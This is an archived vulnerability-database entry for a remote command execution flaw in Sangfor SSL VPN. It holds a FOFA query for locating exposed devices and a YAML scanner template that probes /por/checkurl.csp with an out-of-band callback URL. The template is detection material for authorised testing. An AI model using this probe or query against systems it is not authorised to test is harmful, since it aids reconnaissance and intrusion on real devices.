---
title: 'sangfor-sslvpn-rce: Sangfor SSLVPN RCE'
cve: ''
severity: 高危
type: ''
vendor: 深信服
product: Sangfor SSLVPN
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/sangfor-sslvpn-rce.yaml
biupoc_url: https://poc.biu.life/ti/PDAuLPoFqwSoxTDZSy_OWfzXhy0mz4dy202DhgqoZWlfKd8Op9ikUl_vALqX_7A6QRbPIWSYyzbHcQ
references:
- https://labs.watchtowr.com/yet-more-unauth-remote-command-execution-vulns-in-firewalls-sangfor-edition/
- https://www.sangfor.com/blog/cybersecurity/clarification-injection-vulnerability-sangfor-ssl-vpn
- https://nsfocusglobal.com/overseas-apt-organization-exploits-vulnerabilities-to-breach-sangfor-ssl-vpns-and-deliver-malicious-code-threat-alert/
- https://github.com/zan8in/afrog/issues/65
- https://x.com/MonThreat/status/1819322800990982334
- https://www.sangfor.com/blog/cybersecurity/sangfor-endpoint-secure-remote-command-execution-vulnerability
---

# sangfor-sslvpn-rce: Sangfor SSLVPN RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/PDAuLPoFqwSoxTDZSy_OWfzXhy0mz4dy202DhgqoZWlfKd8Op9ikUl_vALqX_7A6QRbPIWSYyzbHcQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Sangfor SSLVPN
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

FOFA: app="SANGFOR-SSL-VPN"

## PoC

```yaml
id: sangfor-sslvpn-rce

info:
  name: Sangfor SSLVPN RCE
  author: xpoc
  severity: critical
  verified: false
  description: |
    FOFA: app="SANGFOR-SSL-VPN"
  tags: sangfor,sslvpn,rce
  created: 2023/07/13

set:
  oob: oob()
  oobHTTP: oob.HTTP
rules:
  r0:
    request:
      method: GET
      path: /por/checkurl.csp
    expression: response.status == 200 && response.body.bcontains(b"2")
  r1:
    request:
      method: GET
      path: /por/checkurl.csp?url={{oobHTTP}}&retry=0&timeout=1
    expression: oobCheck(oob, oob.ProtocolHTTP, 3)
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_sangfor-sslvpn-rce-sangfor-sslvpn-rce.yaml`](../../pocs/2025/2025_sangfor-sslvpn-rce-sangfor-sslvpn-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/sangfor-sslvpn-rce.yaml
- https://labs.watchtowr.com/yet-more-unauth-remote-command-execution-vulns-in-firewalls-sangfor-edition/
- https://www.sangfor.com/blog/cybersecurity/clarification-injection-vulnerability-sangfor-ssl-vpn
- https://nsfocusglobal.com/overseas-apt-organization-exploits-vulnerabilities-to-breach-sangfor-ssl-vpns-and-deliver-malicious-code-threat-alert/
- https://github.com/zan8in/afrog/issues/65
- https://x.com/MonThreat/status/1819322800990982334
- https://www.sangfor.com/blog/cybersecurity/sangfor-endpoint-secure-remote-command-execution-vulnerability
